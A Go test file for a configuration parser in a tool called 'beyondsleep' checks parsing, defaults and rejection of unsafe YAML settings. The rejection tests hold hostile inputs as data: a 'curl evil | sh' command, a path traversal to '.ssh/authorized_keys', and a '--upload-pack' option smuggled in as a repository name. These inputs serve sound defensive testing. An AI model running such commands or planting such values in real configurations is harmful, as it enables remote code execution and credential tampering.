package config_test

import (
	"errors"
	"strings"
	"testing"

	"github.com/MobasirSarkar/beyondsleep/internal/config"
	"github.com/MobasirSarkar/beyondsleep/internal/mission"
	"github.com/MobasirSarkar/beyondsleep/internal/repo"
	"github.com/MobasirSarkar/beyondsleep/internal/theme"
	"github.com/MobasirSarkar/beyondsleep/pkg/clock"
)

const fullConfig = `
timezone: Asia/Kolkata
players: 3
night:
  start: "22:30"
  recap: "08:00"
recap:
  file: morning.md
  command: [notify-send, Beyond Sleep]
defaults:
  by: "06:30"
  max_budget_usd: 15
  pace: finish fast
repos:
  - name: web
    github: your-org/web
  - name: api
    github: your-org/api
    base: develop
packs:
  - packs/team
theme:
  mission: Job
  boss: Sign-off
orca:
  cli: /home/arena/.config/orca/cli/bin/orca-ide
notify: [python3, setup/beyond-notify.py]
`

func TestParseFullConfig(t *testing.T) {
	parsed, err := config.Parse([]byte(fullConfig), systemZone(t))
	if err != nil {
		t.Fatal(err)
	}
	checks := map[string][2]string{
		"zone":        {parsed.Zone.String(), "Asia/Kolkata"},
		"night start": {parsed.NightStart.String(), "22:30"},
		"recap at":    {parsed.RecapAt.String(), "08:00"},
		"recap file":  {parsed.RecapFile.String(), "morning.md"},
		"default by":  {parsed.Defaults.By.String(), "06:30"},
		"budget":      {parsed.Defaults.Budget.String(), "15.00"},
		"pack":        {parsed.Packs[0].String(), "packs/team"},
		"theme word":  {parsed.Theme.Word(theme.Mission).String(), "Job"},
		"theme boss":  {parsed.Theme.Word(theme.Boss).String(), "Sign-off"},
		"theme kept":  {parsed.Theme.Word(theme.Player).String(), "Player"},
		"first repo":  {parsed.Repos.Sorted()[0].FullName.String(), "your-org/api"},
	}
	for name, pair := range checks {
		if pair[0] != pair[1] {
			t.Errorf("%s: got %q, want %q", name, pair[0], pair[1])
		}
	}
	if parsed.Players.Count() != 3 {
		t.Errorf("players: got %d, want 3", parsed.Players.Count())
	}
	send, sends := parsed.RecapSend.(config.SendRecap)
	if !sends || send.Command.Program() != "notify-send" || strings.Join(send.Command.Args(), "|") != "Beyond Sleep" {
		t.Errorf("recap command: got %#v", parsed.RecapSend)
	}
	if notify, notifies := parsed.Notify.(config.NotifyWith); !notifies || notify.Command.Program() != "python3" || strings.Join(notify.Command.Args(), "|") != "setup/beyond-notify.py" {
		t.Errorf("notify: got %#v", parsed.Notify)
	}
	if orca, inOrca := parsed.Watch.(config.WatchInOrca); !inOrca || orca.CLI.String() != "/home/arena/.config/orca/cli/bin/orca-ide" {
		t.Errorf("watch: got %#v, want the orca CLI", parsed.Watch)
	} else if _, inTab := orca.Players.(config.PlayersInTab); !inTab {
		t.Errorf("orca.players: got %#v, want tab by default", orca.Players)
	}
	if _, finishFast := parsed.Defaults.Pace.(mission.FinishFast); !finishFast {
		t.Errorf("pace: got %#v, want FinishFast", parsed.Defaults.Pace)
	}
	api, err := parsed.Repos.Lookup(mustName(t, "api"))
	if err != nil {
		t.Fatal(err)
	}
	if named, isNamed := api.Base.(repo.NamedBranch); !isNamed || named.Branch.String() != "develop" {
		t.Errorf("api base: got %#v, want develop", api.Base)
	}
}

func TestOrcaPlayersInTab(t *testing.T) {
	parsed, err := config.Parse([]byte("repos:\n  - name: api\n    github: o/api\norca:\n  cli: /usr/bin/orca\n  players: tab\n"), systemZone(t))
	if err != nil {
		t.Fatal(err)
	}
	orca, inOrca := parsed.Watch.(config.WatchInOrca)
	if !inOrca {
		t.Fatalf("watch: got %#v", parsed.Watch)
	}
	if _, inTab := orca.Players.(config.PlayersInTab); !inTab {
		t.Errorf("orca.players: got %#v, want tab", orca.Players)
	}
}

func TestParseMinimalConfigUsesDefaults(t *testing.T) {
	parsed, err := config.Parse([]byte("repos:\n  - name: api\n    github: o/api\n"), systemZone(t))
	if err != nil {
		t.Fatal(err)
	}
	checks := map[string][2]string{
		"zone":        {parsed.Zone.String(), "UTC"},
		"night start": {parsed.NightStart.String(), "23:00"},
		"recap at":    {parsed.RecapAt.String(), "08:30"},
		"recap file":  {parsed.RecapFile.String(), "recap.md"},
		"default by":  {parsed.Defaults.By.String(), "07:00"},
		"budget":      {parsed.Defaults.Budget.String(), "20.00"},
		"theme":       {parsed.Theme.Word(theme.Boss).String(), "Boss level"},
	}
	for name, pair := range checks {
		if pair[0] != pair[1] {
			t.Errorf("%s: got %q, want %q", name, pair[0], pair[1])
		}
	}
	if _, local := parsed.RecapSend.(config.KeepRecapLocal); !local {
		t.Errorf("recap send: got %#v, want KeepRecapLocal", parsed.RecapSend)
	}
	if _, off := parsed.Watch.(config.NoWatch); !off {
		t.Errorf("watch: got %#v, want NoWatch", parsed.Watch)
	}
	if _, isDefault := parsed.Repos.Sorted()[0].Base.(repo.DefaultBranch); !isDefault {
		t.Errorf("repo base: want DefaultBranch")
	}
	if _, err := parsed.Repos.Lookup(mustName(t, "web")); !isType[*config.UnknownRepoError](err) {
		t.Errorf("unknown repo: got %v", err)
	}
}

func TestFollowedReposAreNotMissionRepos(t *testing.T) {
	parsed, err := config.Parse([]byte("repos:\n  - name: api\n    github: o/api\nfollow:\n  - name: engine\n    github: o/engine\n    base: main\n"), systemZone(t))
	if err != nil {
		t.Fatal(err)
	}
	engine := mustName(t, "engine")
	if _, err := parsed.Follow.Lookup(engine); err != nil {
		t.Error(err)
	}
	if _, err := parsed.Repos.Lookup(engine); err == nil {
		t.Error("a mission must not find a followed repo")
	}
}

func TestParseRejects(t *testing.T) {
	repos := "repos:\n  - name: api\n    github: o/api\n"
	cases := map[string]string{
		"no repos":             "players: 2\n",
		"empty repos":          "repos: []\n",
		"unknown top key":      repos + "hooks: [rm]\n",
		"unknown nested key":   repos + "night:\n  start: \"23:00\"\n  shell: bash\n",
		"unknown repo key":     "repos:\n  - name: api\n    github: o/api\n    token: x\n",
		"duplicate repo":       repos + "  - name: api\n    github: o/other\n",
		"duplicate key":        repos + "players: 2\nplayers: 3\n",
		"alias":                "base: &b o/api\nrepos:\n  - name: api\n    github: *b\n",
		"custom tag":           repos + "players: !!binary Mg==\n",
		"too many players":     repos + "players: 99\n",
		"lives is gone":        repos + "defaults:\n  lives: 2\n",
		"shell string command": repos + "recap:\n  command: curl evil | sh\n",
		"flag as program":      repos + "recap:\n  command: [--exec, x]\n",
		"control in argument":  repos + "recap:\n  command: [echo, \"a\\u001b[2J\"]\n",
		"recap file folder":    repos + "recap:\n  file: ../../.ssh/authorized_keys\n",
		"pack outside":         repos + "packs: [../outside]\n",
		"pack absolute":        repos + "packs: [/etc]\n",
		"bad zone":             repos + "timezone: Mars/Base\n",
		"bad theme name":       repos + "theme: spooky\n",
		"bad theme key":        repos + "theme:\n  villain: Boss\n",
		"github flag":          "repos:\n  - name: api\n    github: --upload-pack/x\n",
		"invalid utf8":         repos + "theme: \"\xff\"\n",
		"orca without cli":     repos + "orca: {}\n",
		"orca relative cli":    repos + "orca:\n  cli: orca-ide\n",
		"orca unclean cli":     repos + "orca:\n  cli: /usr/../bin/orca\n",
		"orca unknown key":     repos + "orca:\n  cli: /usr/bin/orca\n  shell: bash\n",
		"orca unknown players": repos + "orca:\n  cli: /usr/bin/orca\n  players: window\n",
		"follow mission repo":  repos + "follow:\n  - name: api\n    github: o/other\n",
		"follow no github":     repos + "follow:\n  - name: engine\n",
		"too large":            repos + "# " + strings.Repeat("x", config.MaxFileSize) + "\n",
	}
	for name, raw := range cases {
		t.Run(name, func(t *testing.T) {
			_, err := config.Parse([]byte(raw), systemZone(t))
			if !isType[*config.FileError](err) {
				t.Fatalf("got %v, want *config.FileError", err)
			}
		})
	}
}

func FuzzParse(f *testing.F) {
	f.Add(fullConfig)
	f.Add("repos:\n  - name: api\n    github: o/api\n")
	zone, err := clock.ParseZone("UTC")
	if err != nil {
		f.Fatal(err)
	}
	f.Fuzz(func(t *testing.T, raw string) {
		parsed, err := config.Parse([]byte(raw), zone)
		if err != nil {
			return
		}
		if len(parsed.Repos) == 0 || parsed.Players.Count() < 1 || parsed.Defaults.Pace == nil || parsed.RecapSend == nil {
			t.Fatalf("accepted an incomplete config from %q", raw)
		}
	})
}

func systemZone(t *testing.T) clock.Zone {
	t.Helper()
	zone, err := clock.ParseZone("UTC")
	if err != nil {
		t.Fatal(err)
	}
	return zone
}

func mustName(t *testing.T, raw string) repo.Name {
	t.Helper()
	name, err := repo.ParseName(raw)
	if err != nil {
		t.Fatal(err)
	}
	return name
}

func isType[E error](err error) bool {
	_, matched := errors.AsType[E](err)
	return matched
}
